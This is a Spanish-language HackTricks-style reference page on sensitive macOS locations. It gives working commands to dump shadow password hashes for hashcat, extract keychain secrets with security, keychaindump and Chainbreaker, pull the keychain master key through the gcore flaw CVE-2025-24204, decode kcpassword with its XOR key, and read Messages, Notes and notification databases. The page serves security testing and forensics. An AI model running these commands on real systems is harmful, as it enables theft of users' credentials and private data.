# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Ubicaciones sensibles de macOS y daemons interesantes

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Contraseñas

### <span class="translation-source-anchor" id="shadow-passwords"></span>Contraseñas shadow

La contraseña shadow se almacena con la configuración del usuario en archivos plist ubicados en **`/var/db/dslocal/nodes/Default/users/`**.\
Se puede usar la siguiente línea de comandos para volcar **toda la información sobre los usuarios** (incluidos los datos de los hashes):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Scripts como este**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) o [**este**](https://github.com/octomagon/davegrohl.git) se pueden usar para transformar el hash al **formato** de **hashcat**.

Una línea de comandos alternativa que volcará las credenciales de todas las cuentas que no sean de servicio en el formato `-m 7100` de hashcat (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Otra forma de obtener el `ShadowHashData` de un usuario es mediante `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Convertir ShadowHashData copiado en Linux

Si el atributo se copió a un equipo Linux para descifrar hashes, guarda **solo sus bytes hexadecimales** (no la etiqueta `ShadowHashData:`) en `shadowhash.hex`. En Ubuntu, `libplist-utils` convierte el plist binario decodificado en XML legible, sin necesidad de `plutil` de macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

En el XML, usa `iterations` y los valores base64 de `salt` y `entropy` de **`SALTED-SHA512-PBKDF2`**, no el verificador SRP independiente. Asigna a `salt_b64` y `entropy_b64` el contenido XML correspondiente `<data>`. Decodifícalos a hexadecimal y crea una sola línea como `$ml$<iterations>$<salt_hex>$<entropy_hex>` para el modo `7100` de Hashcat. Esto es un intento de adivinación sin conexión tras obtener hashes con privilegios; no es un método de acceso inicial ni de escalada de privilegios.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Este archivo **solo se usa** cuando el sistema se ejecuta en **modo de usuario único** (así que no muy a menudo).

### <span class="translation-source-anchor" id="keychain-dump"></span>Volcado del llavero

Ten en cuenta que, al usar el binario security para **volcar las contraseñas descifradas**, aparecerán varios avisos para que el usuario autorice esta operación.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

En las versiones modernas de macOS, los almacenes de respaldo más interesantes suelen ser **`~/Library/Keychains/login.keychain-db`** y **`/Library/Keychains/System.keychain`**. Son archivos respaldados por SQLite, pero el acceso al texto sin cifrar sigue estando mediado por **`securityd`**: robar la base de datos sin procesar solo proporciona principalmente metadatos y blobs cifrados, a menos que también recuperes la contraseña del usuario, `SystemKey` o una clave maestra en memoria.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="keychaindump"></span>[volcado del llavero](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Según este comentario [juuso/keychaindump#10 (comment)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), parece que estas herramientas ya no funcionan en Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Descripción general de Keychaindump

Se desarrolló una herramienta llamada **keychaindump** para extraer contraseñas de los llaveros de macOS, pero tiene limitaciones en versiones más recientes de macOS, como Big Sur, según se indica en un [debate](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Para usar **keychaindump** , el atacante debe obtener acceso y escalar privilegios hasta **root**. La herramienta aprovecha que, de forma predeterminada, el llavero se desbloquea cuando el usuario inicia sesión, por comodidad, lo que permite a las aplicaciones acceder a él sin tener que volver a solicitar la contraseña del usuario. Sin embargo, si el usuario opta por bloquear el llavero después de cada uso, **keychaindump** deja de ser eficaz.

**Keychaindump** funciona atacando un proceso específico llamado **securityd**, que Apple describe como un daemon para operaciones de autorización y criptográficas, fundamental para acceder al llavero. El proceso de extracción consiste en identificar una **clave maestra** derivada de la contraseña de inicio de sesión del usuario. Esta clave es esencial para leer el archivo del llavero. Para localizar la **clave maestra**, **keychaindump** analiza el montón de memoria de **securityd** mediante el comando `vmmap` y busca posibles claves en las áreas marcadas como `MALLOC_TINY`. Se utiliza el siguiente comando para inspeccionar estas ubicaciones de memoria:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Tras identificar posibles claves maestras, **keychaindump** busca en los montones un patrón específico (`0x0000000000000018`) que indique una posible clave maestra. Para utilizar esta clave, se requieren pasos adicionales, incluida la desofuscación, tal como se describe en el código fuente de **keychaindump**. Los analistas que se centren en este ámbito deben tener en cuenta que los datos fundamentales para descifrar el llavero se almacenan en la memoria del proceso **securityd** . Un ejemplo de comando para ejecutar **keychaindump** es:

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>rompecadenas

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) puede extraer los siguientes tipos de información de un llavero de macOS de forma forense:

- Contraseña del llavero con hash, apta para descifrarla con [hashcat](https://hashcat.net/hashcat/) o [John the Ripper](https://www.openwall.com/john/)
- Contraseñas de Internet
- Contraseñas genéricas
- Claves privadas
- Claves públicas
- Certificados X509
- Notas seguras
- Contraseñas de AppleShare

Si se dispone de la contraseña para desbloquear el llavero, de una clave maestra obtenida mediante [volafox](https://github.com/n0fate/volafox) o [volatility](https://github.com/volatilityfoundation/volatility), o de un archivo de desbloqueo como SystemKey, Chainbreaker también proporcionará las contraseñas en texto sin cifrar.

Sin uno de estos métodos para desbloquear el llavero, Chainbreaker mostrará toda la demás información disponible.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Volcar las claves del llavero**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Volcar las claves del llavero (con contraseñas) mediante SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Volcar las claves del llavero (con contraseñas) descifrando el hash**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Volcar las claves del llavero (con contraseñas) con un volcado de memoria**

[Sigue estos pasos](../index.html#dumping-memory-with-osxpmem) para realizar un **volcado de memoria**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Volcar las claves del llavero (con contraseñas) usando la contraseña del usuario**

Si conoces la contraseña del usuario, puedes usarla para **volcar y descifrar los llaveros que le pertenecen**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Clave maestra del llavero mediante la autorización `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) incluyó `/usr/bin/gcore` con la autorización **`com.apple.system-task-ports.read`** , por lo que cualquier administrador local (o aplicación maliciosa firmada) podía volcar **la memoria de cualquier proceso incluso con SIP/TCC aplicados**. Volcar `securityd` revela la **clave maestra del llavero** en texto claro y permite descifrar `login.keychain-db` sin la contraseña del usuario.<sup>[[1]](#references)</sup>

**Prueba rápida en versiones vulnerables (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Introduce la clave hexadecimal extraída en Chainbreaker (`--key <hex>`) para descifrar el llavero de inicio de sesión. Apple eliminó la autorización en **macOS 15.3+**, así que esto solo funciona en versiones de Sequoia sin parches o en sistemas que conservaron el binario vulnerable.

### kcpassword

El archivo **kcpassword** contiene la **contraseña de inicio de sesión del usuario**, pero solo si el propietario del sistema ha **activado el inicio de sesión automático**. De este modo, el usuario inicia sesión automáticamente sin que se le solicite una contraseña (lo cual no es muy seguro).

La contraseña se almacena en el archivo **`/etc/kcpassword`** , codificada mediante XOR con la clave **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Si la contraseña del usuario es más larga que la clave, esta se reutiliza.\
Esto hace que la contraseña sea bastante fácil de recuperar, por ejemplo, mediante scripts como [**este**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Información interesante en las bases de datos

### <span class="translation-source-anchor" id="messages"></span>Mensajes

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Notificaciones

Antes de **Sequoia**, normalmente puedes encontrar el almacén del Centro de notificaciones en **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. En **Sequoia+** , Apple lo trasladó al contenedor de grupo protegido por TCC **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

La mayor parte de la información interesante se almacena en columnas **blob** , así que tendrás que extraer ese contenido y transformarlo en un formato legible (`plutil -p -`, `strings` o un pequeño analizador). Ejemplos de análisis rápido:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Problemas recientes de privacidad (base de datos de NotificationCenter)

- En macOS **14.7–15.1** , Apple almacenaba el contenido de los avisos en la base de datos SQLite `db2/db` sin una redacción adecuada. Las CVE **CVE-2024-44292/44293/40838/54504** permitían a cualquier usuario local leer el texto de las notificaciones de otros usuarios con solo abrir la base de datos (sin aviso de TCC).<sup>[[3]](#references)</sup>
- Apple mitigó este problema trasladando la base de datos a `group.com.apple.usernoted` y protegiéndola con TCC en las versiones más recientes de Sequoia, por lo que en los sistemas actuales normalmente se necesita el contexto de usuario adecuado o eludir TCC para leerla.<sup>[[4]](#references)</sup>
- En sistemas antiguos, copia juntos los archivos `db`, `db-wal` y `db-shm` antes de actualizar o reiniciar si quieres conservar los artefactos.

### <span class="translation-source-anchor" id="notes"></span>Notas

Las **notas** del usuario se pueden encontrar en `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Si la línea anterior genera demasiado ruido, exporta `ZICNOTEDATA.ZDATA`, descomprímelo con gunzip y analiza el protobuf: suele ser más fiable que ejecutar `strings` directamente en SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Tareas en segundo plano / Elementos de inicio de sesión

Desde **Ventura**, los elementos de inicio de sesión aprobados por el usuario y varias tareas en segundo plano se registran en almacenes **BTM** , como **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** , y en la caché del sistema con versiones **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Estos archivos son útiles para identificar rápidamente mecanismos de persistencia, herramientas auxiliares y algunos elementos en segundo plano gestionados por MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Para conocer los mecanismos de persistencia y el funcionamiento interno de BTM, consulta [la página sobre ubicaciones de inicio automático](../../macos-auto-start-locations.md#login-items) y [las notas sobre Background Tasks Management](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Preferencias

En las aplicaciones de macOS, las preferencias se encuentran en **`$HOME/Library/Preferences`** , y en iOS, en `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

En macOS, se puede usar la herramienta CLI **`defaults`** para **modificar el archivo de preferencias**.

**`/usr/sbin/cfprefsd`** posee los servicios XPC `com.apple.cfprefsd.daemon` y `com.apple.cfprefsd.agent`, y se le puede llamar para realizar acciones como modificar preferencias.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>OpenDirectory permisos.plist

El archivo `/System/Library/OpenDirectory/permissions.plist` contiene permisos aplicados a los atributos de los nodos y está protegido por SIP.\
Este archivo otorga permisos a usuarios específicos mediante UUID (no uid), para que puedan acceder a información sensible específica, como `ShadowHashData`, `HeimdalSRPKey` y `KerberosKeys`, entre otros:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Notificaciones del sistema

### <span class="translation-source-anchor" id="darwin-notifications"></span>Notificaciones de Darwin

El daemon principal de notificaciones es **`/usr/sbin/notifyd`**. Para recibir notificaciones, los clientes deben registrarse a través del puerto Mach `com.apple.system.notification_center` (consúltalos con `sudo lsmp -p <pid notifyd>`). El daemon se puede configurar con el archivo `/etc/notify.conf`.

Los nombres usados para las notificaciones son nombres únicos en formato DNS inverso; cuando se envía una notificación a uno de ellos, la reciben los clientes que hayan indicado que pueden gestionarla.

Es posible volcar el estado actual (y ver todos los nombres) enviando la señal SIGUSR2 al proceso notifyd y leyendo el archivo generado: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Centro de notificaciones distribuidas

El **Centro de notificaciones distribuidas** , cuyo binario principal es **`/usr/sbin/distnoted`**, es otra forma de enviar notificaciones. Expone algunos servicios XPC y realiza comprobaciones para intentar verificar a los clientes.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Notificaciones push de Apple (APN)

En este caso, las aplicaciones pueden registrarse para recibir **temas**. El cliente genera un token al conectarse a los servidores de Apple mediante **`apsd`**.\
Entonces, los proveedores también habrán generado un token y podrán conectarse a los servidores de Apple para enviar mensajes a los clientes. Estos mensajes serán recibidos localmente por **`apsd`** , que retransmitirá la notificación a la aplicación que la esté esperando.

Las preferencias se encuentran en `/Library/Preferences/com.apple.apsd.plist`.

Hay una base de datos local de mensajes en macOS, ubicada en `/Library/Application\ Support/ApplePushService/aps.db`, y en iOS, en `/var/mobile/Library/ApplePushService`. Tiene 3 tablas: `incoming_messages`, `outgoing_messages` y `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

También es posible obtener información sobre el daemon y las conexiones mediante:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Notificaciones de usuario

Son notificaciones que el usuario debería ver en la pantalla:

- **`CFUserNotification`**: Estas API ofrecen una forma de mostrar un mensaje emergente en la pantalla.
- **El Bulletin Board**: Muestra en iOS un banner que desaparece y se almacena en el Centro de notificaciones.
- **`NSUserNotificationCenter`**: El servicio heredado del centro de notificaciones en macOS. En versiones anteriores, la base de datos suele estar en `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; en Sequoia y versiones posteriores, se trasladó a `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [HelpNetSecurity – El derecho de macOS gcore permitió extraer la clave maestra del llavero (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Seguridad de las plataformas Apple – Protección de datos del llavero](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Divulgación de la base de datos SQLite del Centro de notificaciones (CVE-2024-44292 y otras)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple aborda las preocupaciones sobre la privacidad en torno a la base de datos del Centro de notificaciones en macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Descifrado de contraseñas en macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashes de ejemplo de Hashcat – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
